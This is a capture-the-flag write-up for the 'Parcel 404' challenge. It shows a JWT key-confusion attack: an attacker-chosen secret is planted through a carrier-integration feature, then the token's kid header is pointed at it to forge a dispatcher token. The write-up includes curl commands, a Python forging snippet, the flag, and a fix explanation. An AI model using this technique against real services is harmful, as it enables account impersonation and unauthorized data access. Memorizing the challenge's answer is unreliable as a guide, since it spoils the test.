# Parcel 404 Writeup

## Overview

ByteExpress signs its session JWTs with a key it loads by _path_: the token's
`kid` header is treated as a `.key` filename under the server's key directory,
and the server reads exactly that file to verify the signature. Carrier
integrations let a logged-in customer write an attacker-chosen signing secret to
a predictable path under that same directory. So we create an integration, point
`kid` at our own secret file, sign a token that claims `sub: dispatcher`, and the
server happily verifies it with our key and treats us as the internal dispatcher
account. That gets us the restricted `lost` queue and the `CYB-404` manifest.

Replace `<CHALLENGE_HOST>:22005` below with the instance you're given.

## Looking around

The homepage lists a few example tracking numbers:

```sh
$ curl -s http://<CHALLENGE_HOST>:22005/ | grep -oE 'CYB-[0-9]+'
CYB-392
CYB-418
CYB-502
```

Tracking `CYB-392` shows it was handled by an internal identity:

```sh
$ curl -s 'http://<CHALLENGE_HOST>:22005/track?id=CYB-392' | grep -i handled
          <li>Handled by: dispatcher</li>
```

So `dispatcher` is a real staff account. The `/faq` page mentions that parcels
which can't be auto-classified are worked from a **dispatch console**, linked
from your account once you log in. That console is at `/staff`, and its
JavaScript names the data endpoints it calls:

```sh
$ curl -s http://<CHALLENGE_HOST>:22005/static/staff.js | head -4
// Dispatch data is fetched from these staff-only endpoints:
//   GET /api/dispatch/queues            -> every queue and its parcel count
//   GET /api/dispatch/parcels?status=   -> parcels in one queue
//   GET /api/dispatch/manifests/<id>    -> the sealed manifest for one parcel
```

## Getting a normal account

Register and log in. The login sets a `token` cookie, which is a JWT:

```sh
$ curl -s -c jar -d 'username=solver&password=password123&password_confirmation=password123' \
    http://<CHALLENGE_HOST>:22005/register -o /dev/null -w '%{http_code}\n'
302
$ curl -s -c jar -d 'username=solver&password=password123' \
    http://<CHALLENGE_HOST>:22005/login -o /dev/null -w '%{http_code}\n'
302
```

Decoding the `token` cookie shows the interesting part — the `kid` header is a
_path_:

```json
{"alg":"HS256","kid":"authentication/v1/customer.key","typ":"JWT"}
{"sub":"solver","aud":"byteexpress","iat":1791552066,"exp":1791555666}
```

The staff endpoints reject our normal token (authorization is by the `sub`
account's `is_staff` flag, and our account isn't staff):

```sh
$ curl -s -b jar 'http://<CHALLENGE_HOST>:22005/api/dispatch/parcels?status=lost'
You don't work here.
```

## Writing our own signing key

The account page links **Manage carrier integrations** (`/settings/integrations`).
Creating one returns a `signing_reference`:

```sh
$ curl -s -b jar -H 'Content-Type: application/json' \
    -d '{"name":"carrierx","webhook_url":"https://example.invalid/hook","secret":"owned-secret"}' \
    http://<CHALLENGE_HOST>:22005/api/integrations
{"id":1,"key_id":"integrations/1/carrierx.key","name":"carrierx","signing_reference":"integrations/1/carrierx.key","status":"active","webhook_url":"https://example.invalid/hook"}
```

The secret we chose (`owned-secret`) is stored server-side at
`integrations/1/carrierx.key`, and the `signing_reference` is exactly the path to
it. Because the JWT `kid` is resolved as a key file, we can set `kid` to this
reference and the server will verify our token with _our_ secret. A token with a
`kid` that doesn't resolve confirms the behaviour:

```sh
$ curl -s -b 'token=<jwt with kid=integrations/999/nope.key>' \
    'http://<CHALLENGE_HOST>:22005/api/dispatch/parcels?status=lost'
{"error":"KID integrations/999/nope.key not found"}
```

## Forging the dispatcher token

Sign a token with:

- header `kid` = our signing reference (`integrations/1/carrierx.key`),
- payload `sub` = `dispatcher`, `aud` = `byteexpress`, plus valid `iat`/`exp`,
- HS256 with our chosen secret (`owned-secret`, used verbatim, not base64).

```python
import jwt, time

tok = jwt.encode(
    {
        "sub": "dispatcher",
        "aud": "byteexpress",
        "iat": int(time.time()) - 60,
        "exp": int(time.time()) + 3600,
    },
    "owned-secret",
    algorithm="HS256",
    headers={"kid": "integrations/1/carrierx.key", "typ": "JWT"},
)
```

Set that as the `token` cookie (in a browser: DevTools → Application → Cookies →
replace `token`). Now the staff endpoints accept us as `dispatcher`:

```sh
$ curl -s -b "token=$TOK" 'http://<CHALLENGE_HOST>:22005/api/dispatch/queues'
[{"count":4,"queue":"delivered"},{"count":1,"queue":"in_transit"},{"count":2,"queue":"investigation"},{"count":1,"queue":"lost"},{"count":1,"queue":"rejected"},{"count":1,"queue":"returned"},{"count":1,"queue":"sorting"}]
```

There's the `lost` queue (which the status dropdown never offered). Listing it
points at the sealed manifest:

```sh
$ curl -s -b "token=$TOK" 'http://<CHALLENGE_HOST>:22005/api/dispatch/parcels?status=lost'
[{"classification":"SEALED","manifest":"/api/dispatch/manifests/CYB-404","recipient":"CLASSIFIED","sender":"CYBERBLITZ","status":"lost","tracking":"CYB-404"}]
```

Following the manifest URL gives the flag in `contents`:

```sh
$ curl -s -b "token=$TOK" 'http://<CHALLENGE_HOST>:22005/api/dispatch/manifests/CYB-404'
{"classification":"SEALED","contents":"CYBLTZ2026{k3y_C0Nfus1onn}","handled_by":null,"recipient":"CLASSIFIED","sender":"CYBERBLITZ","status":"lost","tracking":"CYB-404"}
```

## Flag

```text
CYBLTZ2026{k3y_C0Nfus1onn}
```

## Why it works

Verification uses the attacker-influenced `kid` as a filename to pick the key,
instead of trusting a fixed server key. The carrier-integration feature lets a
customer plant a known secret at a resolvable path, so the "who signed this"
check becomes "verify with whatever key the token names" — key confusion. The
account named in `sub` is then trusted for authorization. The fix is to choose
the verification key from the server's own trust state (session/account), never
from an untrusted header, and to decouple it from user-writable key material.

## Solve script

`sol/solve.py` (requires `requests` and `pyjwt`) automates the whole chain:
register, log in, create an integration, forge the dispatcher token with `kid`
set to the returned signing reference, read the lost queue, and print the
manifest's `contents`.

```sh
$ python3 sol/solve.py http://<CHALLENGE_HOST>:22005
CYBLTZ2026{k3y_C0Nfus1onn}
```
